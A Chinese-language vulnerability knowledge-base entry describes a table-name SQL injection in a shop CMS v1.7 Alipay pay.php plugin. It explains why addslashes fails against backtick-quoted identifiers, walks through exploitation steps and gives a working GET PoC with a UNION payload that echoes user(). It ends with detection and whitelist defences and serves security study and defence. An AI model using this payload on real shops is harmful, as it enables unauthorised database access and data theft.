---
id: web-generic-sqli-shopcms-alipay-pay-order-table-backtick-union
title: 某商城 CMS v1.7 前台 pay.php id 表名注入：pe_dbhold 转义引号后仍经 order_table 取首个下划线前内容拼进 FROM 反引号，闭合表名接 UNION 回显 user()
type: scenario
domain: web
path: web/generic/sqli
technique: shopcms-order-table-backtick-identifier-union-sqli
tags:
- sqli
- php
- mysql
- union
- identifier-injection
- backtick
- table-name-injection
- addslashes-bypass
- shopcms
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
affected_versions: v1.7
verification:
  verified_by: V1341
  verified_at: '2026-12-17T01:40:04+08:00'
  notes: 已对照原文全文与三张图片核对：pay.php pe_dbhold 转义、order_table 取首个下划线前内容拼表名、反引号闭合后 union select 12 列、响应截图 out_trade_no=root@localhost 回显均与原文一致；affected_versions=v1.7 见原文标题
url: /docs/web/generic/sqli/web-generic-sqli-shopcms-alipay-pay-order-table-backtick-union/
draft: false
kb_aliases:
- 某商城cms v1.7 alipay SQL注入
- order_table 表名注入
- order_table 反引号注入
- pay.php id 注入
- alipay pay.php SQL 注入
- addslashes 后表名注入
- 标识符位置注入
---

## 一句话结论

某商城 CMS v1.7 的支付宝支付插件 `include/plugin/payment/alipay/pay.php` 对 `id` 先做 `pe_dbhold()`（`addslashes(htmlspecialchars())`）转义引号，但仍把该值传给 `order_table()` 取第一个 `_` 之前的内容拼成表名（`order_<前缀>`），表名进入 `pe_select` 的 FROM 反引号内未过滤 → 用反引号闭合表名后接 `where 1=1 union select ...-- _` 即可 UNION 注入回显（如 `user()`）。

## 原理

- **入口代码**：
  ```php
  $order_id = pe_dbhold($_g_id);
  $order = $db->pe_select(order_table($order_id), array('order_id'=>$order_id));
  ```
  `pe_dbhold` 对非数组值做 `addslashes(htmlspecialchars($str))` —— 单引号被转义，WHERE 子句 `'{$order_id}'` 无法闭合。
- **表名二次利用**：`order_table($id)` 在 `$id` 含 `_` 时 `explode('_', $id)` 并返回 `"order_{$id_arr[0]}"`，即第一个下划线之前的全部内容（经 addslashes 但反引号、空格、关键字不受影响）；不含 `_` 时返回 `order`。
- **sink**：`pe_select($table, ...)` 拼 SQL 为 ``"select {$field} from `".dbpre."{$table}` {$sqlwhere} limit 1"``（dbpre=`pe_`）。表名被反引号包住，但 `$id_arr[0]` 中的反引号未被过滤 → 用反引号闭合 `pe_order_pay`，后面接 `where 1=1 union select ...` 进入查询；结尾 `-- ` 注释掉 ` limit 1`。整个 payload 不含单引号，addslashes 形同虚设。
- **触发下划线分支**：payload 末尾加一个 `_` 让 `stripos($id, '_') !== false` 成立，`explode` 取到 `_` 之前的部分。
- **回显**：UNION 列数与 `pe_order_pay` 一致（原文用 12 列），结果被页面模板打印（原文截图中表单 `out_trade_no` 输入框的 value 变成 `root@localhost`）。

## 触发条件

- 某商城 CMS v1.7，支付宝（alipay）支付插件启用，`include/plugin/payment/alipay/pay.php` 可直接访问。
- 请求参数 `id` 可控；原文 PoC 为直接 GET，未提及登录要求。
- 后端 `pe_select` 的 FROM 使用反引号拼接且未对 `order_table()` 返回值过滤。

## 利用步骤

1. 访问 `include/plugin/payment/alipay/pay.php?id=...`。
2. 构造 `id=pay` where 1=1 union select user(),2,3,4,5,6,7,8,9,10,11,12-- _`：反引号闭合表名，末尾 `_` 触发 `order_table()` 的下划线分支，`-- ` 注释掉后面的 WHERE 与 ` limit 1`。
3. 得到的 SQL 为 `select * from `pe_order_pay` where 1=1 union select user(),2,3,4,5,6,7,8,9,10,11,12-- ` where ... limit 1`（注释后只剩 union 前段）。
4. 页面回显 UNION 结果（原文截图里 `user()` 的结果出现在 `out_trade_no` 的 value 中）。
5. 调整列数后可继续读其他数据（原文仅演示 `user()`）。

## PoC

```http
GET /phpshe/include/plugin/payment/alipay/pay.php?id=pay`%20where%201=1%20union%20select%20user(),2,3,4,5,6,7,8,9,10,11,12--%20_ HTTP/1.1
Host: 127.0.0.1
```

生成 SQL（`-- ` 注释后的实际执行部分）：

```sql
select * from `pe_order_pay` where 1=1 union select user(),2,3,4,5,6,7,8,9,10,11,12-- ` where `order_id` = '...' limit 1
```

原文响应中 `user()` 结果 `root@localhost` 回显在页面表单的 `out_trade_no` 输入框 value 中。原文未在本库环境复跑。

## 变体与关联

- **同类表名/标识符注入**：值被转义但同一输入又用作表名/列名时，引号转义对反引号等标识符上下文的破坏无效，见 [[web-generic-sqli-desc-backtick-identifier-union-injection]]、[[web-generic-sqli-fastadmin-ajax-weigh-table-param-injection]]。
- **同文章第一处注入**：`cart.php` pintuan 分支 `pintuan_id` → pe_select where 值拼接，见 [[web-generic-sqli-shopcms-cart-pintuan-id-pe-select-where-concat]]。
- **addslashes 边界**：addslashes 只转义 `' " \ NUL`，对反引号、空格、`union`/`select` 关键字完全无效；只要输入能落到反引号包裹的标识符位置，引号转义就形同虚设。

## 检测与防御

- **表名白名单**：`order_table()` 只应返回枚举值（固定表名），不要用 `explode` 拼接任意输入。
- **DB 层**：`pe_select($table, ...)` 的 `$table` 做正则白名单（如 `/^[a-z0-9_]+$/`）；统一参数化，避免把请求值复用为标识符。
- **检测**：`id` 参数含反引号、空格、`union`、`select`、`--`；`pay.php` 响应中出现数据库函数结果（如 `root@localhost`）；SQL 错误日志出现 FROM 子句异常。
- **防御**：关闭详细报错；WAF 对反引号/关键字组合告警。
